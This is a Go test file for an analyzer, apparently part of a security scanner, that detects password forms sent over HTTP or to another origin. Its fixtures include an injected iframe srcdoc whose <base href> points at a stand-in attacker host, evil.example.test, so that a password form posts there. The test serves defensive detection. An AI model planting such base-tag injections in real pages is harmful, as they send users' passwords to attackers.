package formtransport

import (
	"testing"

	"github.com/juraijmughal378-png/b0la-hunt3r/go/internal/models"
)

// Third pass 2026-12-29: a <base href> inside an iframe
// srcdoc document re-targets that document's relative
// form actions, exactly as a top-level base does; the
// sub-document base must not leak to top-level forms.
func TestHardening20261229cSrcdocBase(t *testing.T) {
	entries := Analyze([]models.Exchange{
		page("https://app.example.test/login",
			`<iframe srcdoc="<base href=http://evil.example.test/><form method=post action=/x><input type=password></form>"></iframe>`),
	})
	if e, ok := verdicts(entries)[VerdictSensitiveOverHTTP]; !ok || !e.Loud {
		t.Errorf("srcdoc base entries = %+v, want loud sensitive-over-http", entries)
	}
	if e, ok := verdicts(entries)[VerdictCrossOriginSensitive]; !ok || !e.Loud {
		t.Errorf("srcdoc base entries = %+v, want loud cross-origin-sensitive", entries)
	}
	// Control: the srcdoc base does not re-target a
	// top-level relative form on the same page.
	entries = Analyze([]models.Exchange{
		page("https://app.example.test/login",
			`<iframe srcdoc="<base href=http://evil.example.test/>"></iframe><form method=post action=/login><input type=password></form>`),
	})
	if _, ok := verdicts(entries)[VerdictSensitiveOverHTTP]; ok {
		t.Errorf("srcdoc base leaked to top level: %+v", entries)
	}
	if _, ok := verdicts(entries)[VerdictHTTPSPost]; !ok {
		t.Errorf("top-level control entries = %+v, want https-post", entries)
	}
}
